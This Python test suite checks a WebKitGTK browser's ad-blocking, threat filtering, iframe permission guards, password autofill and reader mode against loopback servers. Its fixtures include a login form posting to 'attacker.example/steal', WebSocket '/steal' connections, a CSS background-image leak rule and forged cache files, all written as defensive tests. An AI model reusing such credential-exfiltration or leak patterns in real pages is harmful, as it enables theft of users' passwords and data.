#!/usr/bin/env python3
"""Headless WebKitGTK 2.54.5 security regression suite.

Exercises the compiled `libbrowser_adblock.so` extension, WebKit ContentRuleList
WebSocket rules, and the actual JS snippets from `passwords.rs` and `reader.rs`
against loopback servers only. Does not modify repo files or `~/.config/vim-browser`.
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import re
import shutil
import struct
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SO_CANDIDATES = [
    ROOT / "target" / "release" / "libbrowser_adblock.so",
    ROOT / "target" / "debug" / "libbrowser_adblock.so",
]


def find_extension_so() -> Path:
    for candidate in SO_CANDIDATES:
        if candidate.is_file():
            return candidate
    raise SystemExit("error: build libbrowser_adblock.so first (cargo build --release --workspace)")


def seahash_64(payload: bytes) -> int:
    def diffuse(x: int) -> int:
        x = (x * 0x6EED0E9DA4D94A4F) & 0xFFFFFFFFFFFFFFFF
        a = x >> 32
        b = x >> 60
        x ^= a >> b
        return (x * 0x6EED0E9DA4D94A4F) & 0xFFFFFFFFFFFFFFFF

    a = 0x16F11FE89B0D677C
    b = 0xB480A793D8E6C86C
    c = 0x6FE2E5AAF078EBC9
    d = 0x14F994A4C5259381
    n = len(payload)
    i = 0
    while i + 8 <= n:
        w = struct.unpack_from("<Q", payload, i)[0]
        a = diffuse(a ^ w)
        a, b, c, d = b, c, d, a
        i += 8
    if i < n:
        rem = payload[i:] + b"\x00" * (8 - (n - i))
        w = struct.unpack("<Q", rem)[0]
        a = diffuse(a ^ w)
        a, b, c, d = b, c, d, a
    return diffuse(a ^ b ^ c ^ d ^ n)


def forge_dat_bytes(src: Path) -> bytes:
    data = bytearray(src.read_bytes())
    data[32:36] = struct.pack("<I", 0x7FFFFFF0)
    h = seahash_64(bytes(data[32:]))
    data[8:16] = struct.pack("<Q", h)
    return bytes(data)


def stamp_for_dir(filters_dir: Path, names: list[str] | None = None) -> str:
    if names is None:
        files = sorted(p for p in filters_dir.iterdir() if p.is_file() and p.suffix == ".txt")
    else:
        files = sorted(p for p in (filters_dir / n for n in names) if p.is_file())
    lines = []
    for p in files:
        st = p.stat()
        ns = st.st_mtime_ns
        lines.append(f"{p.name}\t{st.st_size}\t{ns // 1_000_000_000}:{ns % 1_000_000_000}\n")
    return "".join(lines)


def extract_password_js(fn_name: str, replacements: dict[str, str]) -> str:
    src = (ROOT / "crates" / "app" / "src" / "passwords.rs").read_text(encoding="utf-8")
    helpers_match = re.search(r'const PASSWORD_FORM_HELPERS_JS: &str = r#"(.*?)"#;', src, re.DOTALL)
    if not helpers_match:
        raise AssertionError("could not extract PASSWORD_FORM_HELPERS_JS")
    pattern = rf"pub fn {fn_name}\(.*?r#\"(.*?)\"#\s*\)"
    match = re.search(pattern, src, re.DOTALL)
    if not match:
        raise AssertionError(f"could not extract JS template from {fn_name}")
    repls = {"PASSWORD_FORM_HELPERS_JS": helpers_match.group(1), **replacements}

    def replace_token(m: re.Match[str]) -> str:
        tok = m.group(0)
        if tok == "{{":
            return "{"
        if tok == "}}":
            return "}"
        key = m.group(1)
        return repls[key] if key in repls else tok

    return re.sub(r"\{\{|\}\}|\{([A-Za-z_][A-Za-z0-9_]*)\}", replace_token, match.group(1))


def check_webkit_privacy_features() -> None:
    src = (ROOT / "crates" / "app" / "src" / "window.rs").read_text(encoding="utf-8")
    enabled_m = re.search(r"const ENABLED_WEBKIT_FEATURES: &\[&str\] = &\[(.*?)\];", src, re.S)
    disabled_m = re.search(r"const DISABLED_WEBKIT_FEATURES: &\[&str\] = &\[(.*?)\];", src, re.S)
    if not enabled_m or not disabled_m:
        raise AssertionError("could not extract WebKit feature constants from window.rs")
    enabled = re.findall(r'"([^"]+)"', enabled_m.group(1))
    disabled = re.findall(r'"([^"]+)"', disabled_m.group(1))
    assert enabled and disabled, (enabled, disabled)
    code = f"""
import gi, json
gi.require_version("WebKit", "6.0")
from gi.repository import WebKit
settings = WebKit.Settings()
fl = WebKit.Settings.get_all_features()
by_id = {{fl.get(i).get_identifier(): fl.get(i) for i in range(fl.get_length())}}
enabled = {enabled!r}
disabled = {disabled!r}
missing = [k for k in enabled + disabled if k not in by_id]
assert not missing, f"missing WebKit feature IDs: {{missing}}"
for k in enabled:
    settings.set_feature_enabled(by_id[k], True)
    assert settings.get_feature_enabled(by_id[k]) is True, k
for k in disabled:
    settings.set_feature_enabled(by_id[k], False)
    assert settings.get_feature_enabled(by_id[k]) is False, k
print("FEATURES_OK")
"""
    proc = subprocess.run(["python3", "-c", code], capture_output=True, text=True, timeout=15)
    if proc.returncode != 0 or "FEATURES_OK" not in proc.stdout:
        raise AssertionError(f"feature check failed\nSTDOUT: {proc.stdout}\nSTDERR: {proc.stderr}")


def extract_reader_js() -> str:
    src = (ROOT / "crates" / "app" / "src" / "reader.rs").read_text(encoding="utf-8")
    match = re.search(r'pub const TOGGLE_READER_JS: &str = r##"(.*?)"##;', src, re.DOTALL)
    if not match:
        raise AssertionError("could not extract TOGGLE_READER_JS")
    return match.group(1)


class TestServer:
    def __init__(self, bind_host: str = "0.0.0.0") -> None:
        self.hits: list[tuple[str, str | None, str, str | None, str | None, str | None]] = []
        self.port = 0
        parent = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, *args):  # noqa: A002
                pass

            def do_GET(self):
                p = parent.port
                self.send_ws = self.headers.get("Upgrade", "").lower() == "websocket"
                parent.hits.append(
                    (
                        "GET",
                        self.headers.get("Host"),
                        self.path,
                        self.headers.get("Referer"),
                        self.headers.get("Sec-GPC"),
                        "ws" if self.send_ws else None,
                    )
                )
                if self.send_ws:
                    key = self.headers.get("Sec-WebSocket-Key", "")
                    acc = base64.b64encode(
                        hashlib.sha1(
                            (key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode()
                        ).digest()
                    ).decode()
                    self.send_response(101)
                    self.send_header("Upgrade", "websocket")
                    self.send_header("Connection", "Upgrade")
                    self.send_header("Sec-WebSocket-Accept", acc)
                    self.end_headers()
                    time.sleep(0.1)
                    return

                path = self.path.split("?", 1)[0]
                if path == "/parent":
                    body = f'<html><body><iframe src="http://localhost:{p}/child"></iframe></body></html>'
                elif path == "/child":
                    body = f'<html><body><img src="http://127.0.0.1:{p}/x.png"><img src="http://localhost:{p}/s.png"></body></html>'
                elif path == "/parent-shield":
                    body = f'<html><body><iframe referrerpolicy="no-referrer" src="http://localhost:{p}/child-ad"></iframe></body></html>'
                elif path == "/child-ad":
                    body = f'<html><body><script src="http://127.0.0.2:{p}/ad.js"></script></body></html>'
                elif path == "/parent-perm":
                    body = (
                        f'<html><body><script>'
                        f'window.addEventListener("message",function(e){{document.title=String(e.data);}});'
                        f'</script><iframe src="http://localhost:{p}/child-perm"></iframe></body></html>'
                    )
                elif path == "/child-perm":
                    body = (
                        "<html><body><script>"
                        "var out=[];"
                        "Notification.requestPermission().then(function(r){out.push('n:'+r);"
                        "navigator.geolocation.getCurrentPosition(function(){out.push('g:ok')},function(){out.push('g:err')});"
                        "navigator.mediaDevices.getUserMedia({video:true}).then(function(){out.push('m:ok')},function(){out.push('m:err')});"
                        "navigator.clipboard.readText().then(function(){out.push('c:ok')},function(){out.push('c:err')});"
                        "navigator.clipboard.writeText('x').then(function(){out.push('cw:ok')},function(){out.push('cw:err')});"
                        "try{new Notification('hi');out.push('nc:ok');}catch(_){out.push('nc:err');}"
                        "out.push('gp:'+(navigator.getGamepads().length));"
                        "if(navigator.requestMIDIAccess){navigator.requestMIDIAccess().then(function(){out.push('mi:ok')},function(){out.push('mi:err')});}else{out.push('mi:err');}"
                        "setTimeout(function(){parent.postMessage(out.sort().join(','),'*');},120);"
                        "});"
                        "</script></body></html>"
                    )
                elif path == "/parent-opaque-perm":
                    srcdoc = (
                        "<script>"
                        "var out=[];"
                        "Notification.requestPermission().then(function(r){out.push('n:'+r);"
                        "navigator.geolocation.getCurrentPosition(function(){out.push('g:ok')},function(){out.push('g:err')});"
                        "navigator.mediaDevices.getUserMedia({video:true}).then(function(){out.push('m:ok')},function(){out.push('m:err')});"
                        "navigator.clipboard.readText().then(function(){out.push('c:ok')},function(){out.push('c:err')});"
                        "navigator.clipboard.writeText('x').then(function(){out.push('cw:ok')},function(){out.push('cw:err')});"
                        "try{new Notification('hi');out.push('nc:ok');}catch(_){out.push('nc:err');}"
                        "out.push('gp:'+(navigator.getGamepads().length));"
                        "if(navigator.requestMIDIAccess){navigator.requestMIDIAccess().then(function(){out.push('mi:ok')},function(){out.push('mi:err')});}else{out.push('mi:err');}"
                        "setTimeout(function(){parent.postMessage(out.sort().join(','),'*');},120);"
                        "});"
                        "</script>"
                    ).replace('"', "&quot;")
                    body = (
                        '<html><body><script>'
                        'window.addEventListener("message",function(e){document.title=String(e.data);});'
                        f'</script><iframe srcdoc="{srcdoc}"></iframe></body></html>'
                    )
                elif path == "/removeparam-page":
                    body = f'<html><body><img src="http://127.0.0.2:{p}/p.png?keep=1&amp;track=secret"></body></html>'
                elif path == "/redirect-page":
                    body = (
                        f'<html><body><script>window.__redir_ran="no";window.__redir_ev="none";</script>'
                        f'<script src="http://127.0.0.2:{p}/redir.js" '
                        f'onload="window.__redir_ev=\'load\'" onerror="window.__redir_ev=\'error\'"></script>'
                        f'<script>setTimeout(function(){{document.title=window.__redir_ev+":"+window.__redir_ran;}},100);</script></body></html>'
                    )
                elif path == "/redir.js":
                    body = 'window.__redir_ran="server";'
                elif path == "/cosmetic-page":
                    body = (
                        '<html><body>'
                        '<div class="generic-banner">ad</div>'
                        '<div id="toString">proto</div>'
                        '<form class="clobbered-ad"><input name="id"><input name="classList"></form>'
                        '<div class="styled-ad">promo</div>'
                        '<div class="style-leak">leak</div>'
                        '<div class="ok-box">keep</div>'
                        '</body></html>'
                    )
                elif path == "/cosmetic-spa":
                    body = (
                        '<html><body>'
                        '<div class="generic-banner">ad</div>'
                        '<script>'
                        'window.addEventListener("load",function(){'
                        'setTimeout(function(){'
                        'var before=getComputedStyle(document.querySelector(".generic-banner")).display;'
                        'document.title="before:"+before;'
                        'history.pushState(null,"","/generichide-route");'
                        '},150);'
                        '});'
                        '</script>'
                        '</body></html>'
                    )
                elif path == "/ping-page":
                    body = '<html><body><a id="p" href="/done" ping="/ping-hit">go</a><script>setTimeout(()=>document.getElementById("p").click(),50)</script></body></html>'
                elif path == "/iframe-phish":
                    body = f'<html><body><iframe src="http://localhost:{p}/secret"></iframe></body></html>'
                elif path == "/ws-v4":
                    body = f'<html><body><script>var ws=new WebSocket("ws://127.0.0.2:{p}/steal");ws.onopen=()=>document.title="WS_OPEN";ws.onerror=()=>document.title="WS_BLOCKED";</script></body></html>'
                elif path == "/ws-v6":
                    body = f'<html><body><script>var ws=new WebSocket("ws://[::ffff:127.0.0.2]:{p}/steal");ws.onopen=()=>document.title="WS_OPEN";ws.onerror=()=>document.title="WS_BLOCKED";</script></body></html>'
                elif path == "/secret":
                    body = "<html><head><title>LEAKED</title></head><body>secret</body></html>"
                elif path == "/ad.js":
                    body = "window.__ad_loaded = true;"
                elif path == "/pw-stealth":
                    body = '<html><body><form><input type="password" style="opacity:0.01;width:1px;height:1px;clip-path:inset(100%)"></form></body></html>'
                elif path == "/pw-xorigin":
                    body = '<html><body><form action="https://attacker.example/steal"><input type="text" name="u"><input type="password" name="p"></form></body></html>'
                elif path == "/pw-frame":
                    body = '<iframe src="/pw-ok"></iframe>'
                elif path == "/pw-frame-hidden":
                    body = '<iframe style="display:none" src="/pw-ok"></iframe>'
                elif path == "/pw-frame-foreign":
                    body = f'<iframe src="http://127.0.0.2:{self.server.server_port}/pw-ok"></iframe>'
                elif path == "/pw-frame-action":
                    body = '<iframe src="/pw-xorigin"></iframe>'
                elif path == "/pw-purposes":
                    body = ('<form><input autocomplete=username><input autocomplete=one-time-code>'
                            '<input type=password autocomplete="section-id one-time-code">'
                            '<input type=password autocomplete=new-password>'
                            '<input type=password autocomplete=current-password></form>')
                elif path == "/pw-change":
                    body = '<form><input type=password autocomplete=current-password value=old><input type=password autocomplete=new-password><input type=password autocomplete=new-password></form>'
                elif path == "/pw-short":
                    body = '<input type=password maxlength=10>'
                elif path == "/pw-pattern":
                    body = '<input type=password pattern="[0-9]+">'
                elif path == "/pw-ok":
                    body = '<html><body><form action="/login"><input type="text" name="u"><input type="password" name="p"></form></body></html>'
                elif path == "/reader-deep":
                    shallow = "Shallow article content for reader verification. " * 6
                    body = (
                        f"<html><body><article><p>{shallow}</p>"
                        + "<div>" * 150
                        + "<p>DEEP_SENTINEL_MUST_NOT_APPEAR</p>"
                        + "</div>" * 150
                        + "</article></body></html>"
                    )
                else:
                    body = "<html><head><title>OK</title></head><body>ok</body></html>"
                data = body.encode()
                ctype = (
                    "application/javascript"
                    if path.endswith(".js")
                    else "image/png"
                    if path.endswith(".png")
                    else "text/html"
                )
                self.send_response(200)
                self.send_header("Content-Type", ctype)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)

            def do_POST(self):
                parent.hits.append(
                    ("POST", self.headers.get("Host"), self.path, self.headers.get("Referer"), self.headers.get("Sec-GPC"), None)
                )
                self.send_response(204)
                self.end_headers()

        self.srv = HTTPServer((bind_host, 0), Handler)
        self.port = self.srv.server_port
        self.thread = threading.Thread(target=self.srv.serve_forever, daemon=True)
        self.thread.start()

    def close(self) -> None:
        self.srv.shutdown()
        self.srv.server_close()


def run_case(
    so_path: Path,
    srv: TestServer,
    urls: list[str],
    rules_map: dict[str, str],
    disabled_hosts: str = "",
    ws_rules: list[dict] | None = None,
    forged_cache: str | None = None,
    eval_js: str | None = None,
    world: str | None = None,
    wait_ms: int = 750,
) -> tuple[dict, str, list]:
    srv.hits.clear()
    tmp = Path(tempfile.mkdtemp(prefix="browser-sec-"))
    filters = tmp / "filters"
    cache = tmp / "cache"
    shield = tmp / "shield"
    ext_dir = tmp / "ext"
    store_dir = tmp / "store"
    for d in (filters, cache, shield, ext_dir, store_dir):
        d.mkdir(parents=True, exist_ok=True)
    shutil.copy(so_path, ext_dir / "libbrowser_adblock.so")
    for name, content in rules_map.items():
        (filters / name).write_text(content, encoding="utf-8")
    (shield / "shield_disabled.txt").write_text(disabled_hosts, encoding="utf-8")
    pinned_res = Path.home() / ".config" / "vim-browser" / "filters" / "resources.json"
    if "resources.json" not in rules_map and pinned_res.is_file():
        shutil.copy(pinned_res, filters / "resources.json")

    if forged_cache == "engine":
        real = Path.home() / ".cache" / "vim-browser" / "adblock" / "engine.dat"
        if real.is_file():
            (cache / "engine.dat").write_bytes(forge_dat_bytes(real))
            (cache / "engine.stamp").write_text(stamp_for_dir(filters), encoding="utf-8")
    elif forged_cache == "threat":
        real = Path.home() / ".cache" / "vim-browser" / "adblock" / "threat-engine.dat"
        if real.is_file():
            (cache / "threat-engine.dat").write_bytes(forge_dat_bytes(real))
            (cache / "threat-engine.stamp").write_text(
                stamp_for_dir(filters, ["phishing-filter.txt", "urlhaus-domains.txt", "ublock-badware.txt"]),
                encoding="utf-8",
            )

    display = f":{(os.getpid() % 40) + 20}"
    bway = subprocess.Popen(["gtk4-broadwayd", display], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(0.25)
    env = os.environ.copy()
    env["GDK_BACKEND"] = "broadway"
    env["BROADWAY_DISPLAY"] = display
    env["BROWSER_PROFILE"] = "1"
    payload = json.dumps(
        {
            "enabled": True,
            "filters_dir": str(filters),
            "shield_disabled_file": str(shield / "shield_disabled.txt"),
            "cache_dir": str(cache),
            "strip_referer": True,
            "config_file": str(shield / "adblock_config.json"),
        }
    )
    script = f"""
import gi, json
gi.require_version("Gtk", "4.0")
gi.require_version("WebKit", "6.0")
from gi.repository import Gtk, WebKit, GLib

ctx = WebKit.WebContext.get_default()
ctx.add_path_to_sandbox({str(ext_dir)!r}, True)
ctx.add_path_to_sandbox({str(filters)!r}, True)
ctx.add_path_to_sandbox({str(cache)!r}, True)
ctx.add_path_to_sandbox({str(shield)!r}, True)
ud = GLib.Variant.new_string({payload!r})
ctx.connect("initialize-web-process-extensions", lambda c: (c.set_web_process_extensions_directory({str(ext_dir)!r}), c.set_web_process_extensions_initialization_user_data(ud)))

loop = GLib.MainLoop()
ucm = WebKit.UserContentManager()
wv = WebKit.WebView(user_content_manager=ucm)
win = Gtk.Window()
win.set_default_size(1280, 800)
win.set_child(wv)
win.present()
out = {{"crashed": False, "title": None, "uri": None, "eval": None}}
wv.connect("web-process-terminated", lambda _, r: out.__setitem__("crashed", str(r)))
urls = {urls!r}
idx = [0]

def start():
    wv.load_uri(urls[0])
    idx[0] = 1
    GLib.timeout_add({wait_ms}, step)

def on_eval(view, res):
    try:
        val = view.evaluate_javascript_finish(res)
        out["eval"] = val.to_string() if val else None
    except Exception as err:
        out["eval"] = f"ERR:{{err}}"
    print("OUT:" + json.dumps(out))
    loop.quit()

def step():
    if idx[0] < len(urls):
        wv.load_uri(urls[idx[0]])
        idx[0] += 1
        return True
    out["title"] = wv.get_title()
    out["uri"] = wv.get_uri()
    js = {eval_js!r}
    if js is not None:
        wv.evaluate_javascript(js, -1, {world!r}, None, None, on_eval)
        return False
    print("OUT:" + json.dumps(out))
    loop.quit()
    return False

ws_rules = {ws_rules!r}
if ws_rules:
    store = WebKit.UserContentFilterStore.new({str(store_dir)!r})
    def on_saved(s, r):
        ucm.add_filter(s.save_finish(r))
        start()
    store.save("threat-ws", GLib.Bytes.new(json.dumps(ws_rules).encode()), None, on_saved)
else:
    start()
loop.run()
"""
    try:
        proc = subprocess.run(["python3", "-c", script], env=env, capture_output=True, text=True, timeout=20)
        line = next((l for l in proc.stdout.splitlines() if l.startswith("OUT:")), None)
        if not line:
            raise AssertionError(f"webkit script failed\nSTDOUT: {proc.stdout}\nSTDERR: {proc.stderr}")
        return json.loads(line[4:]), proc.stderr, list(srv.hits)
    finally:
        bway.terminate()
        try:
            bway.wait(timeout=3)
        except subprocess.TimeoutExpired:
            bway.kill()
        shutil.rmtree(tmp, ignore_errors=True)


def main() -> int:
    so_path = find_extension_so()
    srv = TestServer("0.0.0.0")
    p = srv.port
    passed = 0
    try:
        # 1. Forged engine.dat & threat-engine.dat do not crash WebKitWebProcess.
        if (Path.home() / ".cache" / "vim-browser" / "adblock" / "engine.dat").is_file():
            out, stderr, _ = run_case(so_path, srv, [f"http://127.0.0.1:{p}/"], {"ads.txt": "||ads.example^$third-party\n"}, forged_cache="engine")
            assert out["crashed"] is False, out
            assert "rejecting invalid cache engine.dat" in stderr, stderr
            passed += 1
            print("PASS forged engine.dat")
        if (Path.home() / ".cache" / "vim-browser" / "adblock" / "threat-engine.dat").is_file():
            out, stderr, hits = run_case(so_path, srv, [f"http://127.0.0.1:{p}/secret"], {"phishing-filter.txt": "||127.0.0.1^$all\n"}, forged_cache="threat")
            assert out["crashed"] is False and out["uri"] == "about:blank" and not hits, (out, hits, stderr)
            assert "rejecting invalid cache threat-engine.dat" in stderr, stderr
            passed += 1
            print("PASS forged threat-engine.dat")

        # 2. Cross-origin iframe Referer stripping + <a ping> blocking.
        out, _, hits = run_case(so_path, srv, [f"http://127.0.0.1:{p}/parent", f"http://127.0.0.1:{p}/ping-page"], {"ads.txt": "||ads.example^$third-party\n"})
        assert out["crashed"] is False
        assert not any(h[0] == "POST" and h[2] == "/ping-hit" for h in hits), hits
        x_hit = next(h for h in hits if h[2] == "/x.png")
        s_hit = next(h for h in hits if h[2] == "/s.png")
        assert x_hit[3] is None, x_hit
        assert s_hit[3] == f"http://localhost:{p}/child", s_hit
        assert x_hit[4] == "1" and s_hit[4] == "1", (x_hit, s_hit)
        passed += 1
        print("PASS iframe Referer + ping blocking")

        # 3. Cross-origin iframe without Referer cannot inherit parent :shield off.
        out, _, hits = run_case(so_path, srv, [f"http://127.0.0.1:{p}/parent-shield"], {"ads.txt": "||127.0.0.2^$third-party\n"}, disabled_hosts="127.0.0.1\n")
        assert not any(h[2] == "/ad.js" for h in hits), hits
        passed += 1
        print("PASS iframe shield-off isolation")

        # 0. WebKitGTK privacy feature IDs exist and take effect.
        check_webkit_privacy_features()
        passed += 1
        print("PASS WebKit privacy feature IDs")

        # 4. Cross-origin and opaque srcdoc iframe permission guard.
        out, _, _ = run_case(so_path, srv, [f"http://127.0.0.1:{p}/parent-perm"], {"ads.txt": "||ads.example^$third-party\n"}, wait_ms=900)
        assert out["title"] == "c:err,cw:err,g:err,gp:0,m:err,mi:err,n:denied,nc:err", out
        passed += 1
        print("PASS cross-origin iframe permission guard")

        out, _, _ = run_case(so_path, srv, [f"http://127.0.0.1:{p}/parent-opaque-perm"], {"ads.txt": "||ads.example^$third-party\n"}, wait_ms=900)
        assert out["title"] == "c:err,cw:err,g:err,gp:0,m:err,mi:err,n:denied,nc:err", out
        passed += 1
        print("PASS opaque srcdoc iframe permission guard")

        # 4b. Wave 5b/6b: $removeparam (image + document), $redirect data: load, generic cosmetics, :style() sanitization, and SPA generichide clearing.
        out, _, hits = run_case(
            so_path,
            srv,
            [f"http://127.0.0.1:{p}/removeparam-page"],
            {"ads.txt": "||127.0.0.2^$removeparam=track,image\n"},
        )
        assert out["crashed"] is False, out
        img_hits = [h for h in hits if h[2].startswith("/p.png")]
        assert img_hits and all("track=" not in h[2] and h[2] == "/p.png?keep=1" for h in img_hits), hits
        passed += 1
        print("PASS $removeparam rewrite (image)")

        out, _, hits = run_case(
            so_path,
            srv,
            [f"http://127.0.0.1:{p}/?keep=1&track=secret"],
            {"ads.txt": "||127.0.0.1^$removeparam=track\n"},
        )
        assert out["crashed"] is False, out
        doc_hits = [h for h in hits if h[2].startswith("/?")]
        assert doc_hits and all("track=" not in h[2] and h[2] == "/?keep=1" for h in doc_hits), hits
        passed += 1
        print("PASS $removeparam rewrite (document)")

        pinned_res = Path.home() / ".config" / "vim-browser" / "filters" / "resources.json"
        if pinned_res.is_file():
            out, _, hits = run_case(
                so_path,
                srv,
                [f"http://127.0.0.1:{p}/redirect-page"],
                {"ads.txt": "||127.0.0.2^$script,redirect=brave-fix.js\n"},
                wait_ms=900,
            )
            assert out["crashed"] is False, out
            assert out["title"] == "load:no", (out, hits)
            assert not any(h[2] == "/redir.js" for h in hits), hits
            passed += 1
            print("PASS $redirect=brave-fix.js (data: load)")
        else:
            print("SKIP $redirect (no ~/.config/vim-browser/filters/resources.json)")

        cosmetic_js = (
            '(function(){'
            'var g1=getComputedStyle(document.querySelector(".generic-banner")).display;'
            'var proto=getComputedStyle(document.getElementById("toString")).display;'
            'var clob=getComputedStyle(document.querySelector(".clobbered-ad")).display;'
            'var s=getComputedStyle(document.querySelector(".styled-ad")).visibility;'
            'var k=getComputedStyle(document.querySelector(".ok-box")).display;'
            'history.pushState(null,"","/generichide-route");'
            'return g1+"|"+proto+"|"+clob+"|"+s+"|"+k;'
            '})()'
        )
        out, _, hits = run_case(
            so_path,
            srv,
            [f"http://127.0.0.1:{p}/cosmetic-page"],
            {
                "ads.txt": (
                    "##.generic-banner\n"
                    "###toString\n"
                    "##.clobbered-ad\n"
                    "127.0.0.1##.styled-ad:style(visibility: hidden !important;)\n"
                    f"127.0.0.1##.style-leak:style(background-image: url(http://127.0.0.2:{p}/css-leak.png);)\n"
                    "@@||127.0.0.1*/generichide-route$generichide\n"
                )
            },
            eval_js=cosmetic_js,
            wait_ms=900,
        )
        assert out["crashed"] is False and out["eval"] == "none|none|none|hidden|block", out
        assert not any(h[2] == "/css-leak.png" for h in hits), hits
        passed += 1
        print("PASS generic cosmetics, proto/clobber guards, and :style() sanitization")

        out, _, _ = run_case(
            so_path,
            srv,
            [f"http://127.0.0.1:{p}/cosmetic-spa"],
            {
                "ads.txt": (
                    "##.generic-banner\n"
                    "127.0.0.1##.styled-ad:style(visibility: hidden !important;)\n"
                    "@@||127.0.0.1*/generichide-route$generichide\n"
                )
            },
            eval_js='(function(){var s=document.getElementById("__browser_adblock_generic_css");var d=getComputedStyle(document.querySelector(".generic-banner")).display;return (s?"present":"absent")+"|"+d;})()',
            wait_ms=900,
        )
        assert out["title"] == "before:none" and out["eval"] == "absent|block", out
        passed += 1
        print("PASS SPA generichide clears stale generic CSS")

        # 5. Threat engine: IPv4-mapped IPv6, ublock-badware $doc, and iframe $document.
        for label, urls, rules in [
            ("v4mapped threat", [f"http://[::ffff:127.0.0.1]:{p}/secret"], {"urlhaus-domains.txt": "||127.0.0.1^$all\n"}),
            ("badware $doc", [f"http://127.0.0.1:{p}/secret"], {"ublock-badware.txt": "||127.0.0.1^$doc\n"}),
            ("iframe $document", [f"http://127.0.0.1:{p}/iframe-phish"], {"phishing-filter.txt": "||localhost^$document\n"}),
        ]:
            out, _, hits = run_case(so_path, srv, urls, rules)
            assert out["crashed"] is False, out
            assert not any(h[2] == "/secret" for h in hits), (label, out, hits)
            passed += 1
            print(f"PASS {label}")

        # 6. WebSocket ContentRuleList blocks ws:// and ws://[::ffff:...].
        ws_rules = [
            {"trigger": {"url-filter": r"^wss?://([^/]+\.)?127\.0\.0\.2\.?[:/]"}, "action": {"type": "block"}},
            {"trigger": {"url-filter": r"^wss?://\[::ffff:7f00:2\][:/]"}, "action": {"type": "block"}},
        ]
        for label, path in [("ws ipv4", "/ws-v4"), ("ws v4mapped", "/ws-v6")]:
            out, _, hits = run_case(so_path, srv, [f"http://127.0.0.2:{p}{path}"], {}, ws_rules=ws_rules)
            assert out["title"] == "WS_BLOCKED", (label, out)
            assert not any(h[5] == "ws" for h in hits), (label, hits)
            passed += 1
            print(f"PASS {label}")

        # 7. Real passwords.rs JS and reader.rs depth guard inside WebKitGTK DOM.
        expected_origin = f'"http://127.0.0.1:{p}"'
        fill_js = extract_password_js(
            "autofill_js",
            {
                "origin_lit": expected_origin,
                "user_lit": '"alice"',
                "pass_lit": '"secret"',
                "fill_password": "true",
                "fill_user": "true",
            },
        )
        gen_js = extract_password_js(
            "fill_generated_password_js",
            {"origin_lit": expected_origin, "pass_lit": '"G3n!Pass12345678"'},
        )
        reader_js = (
            "(function(){var r="
            + extract_reader_js()
            + ';var el=document.getElementById("__browser_reader_overlay");'
            + 'var t=el?el.textContent:"";'
            + 'return r+"|shallow:"+(t.indexOf("Shallow article")!==-1)+"|deep:"+(t.indexOf("DEEP_SENTINEL_MUST_NOT_APPEAR")!==-1);})()'
        )
        field_values = ' + "|" + Array.from(document.querySelectorAll("input"), e => e.value).join("|")'
        for label, path, js, expected in [
            ("autofill stealth", "/pw-stealth", fill_js, "no_form"),
            ("autofill cross-origin", "/pw-xorigin", fill_js, "cross_origin_form"),
            ("same-origin frame", "/pw-frame", fill_js.rstrip(';') + ' + "|" + frames[0].document.querySelector("[name=p]").value', "filled|secret"),
            ("hidden frame", "/pw-frame-hidden", fill_js, "no_form"),
            ("foreign frame", "/pw-frame-foreign", fill_js, "no_form"),
            ("frame action", "/pw-frame-action", fill_js, "cross_origin_form"),
            ("login field purposes", "/pw-purposes", fill_js.rstrip(";") + field_values, "filled|alice||||secret"),
            ("generation field purposes", "/pw-purposes", gen_js.rstrip(";") + field_values, "filled||||G3n!Pass12345678|"),
            ("autofill valid", "/pw-ok", fill_js, "filled"),
            ("pw gen cross-origin", "/pw-xorigin", gen_js, "cross_origin_form"),
            ("change password", "/pw-change", gen_js.rstrip(";") + field_values, "filled|old|G3n!Pass12345678|G3n!Pass12345678"),
            ("length constraint", "/pw-short", gen_js, "length:8:10"),
            ("pattern constraint", "/pw-pattern", gen_js, "pattern"),
            ("pw gen valid", "/pw-ok", gen_js, "filled"),
            ("reader depth guard", "/reader-deep", reader_js, "on|shallow:true|deep:false"),
        ]:
            out, _, _ = run_case(so_path, srv, [f"http://127.0.0.1:{p}{path}"], {}, eval_js=js, world="browser_isolated")
            assert out["eval"] == expected, (label, out)
            passed += 1
            print(f"PASS {label}")

        print(f"ALL {passed} WEBKIT SECURITY CHECKS PASSED")
        return 0
    finally:
        srv.close()


if __name__ == "__main__":
    sys.exit(main())
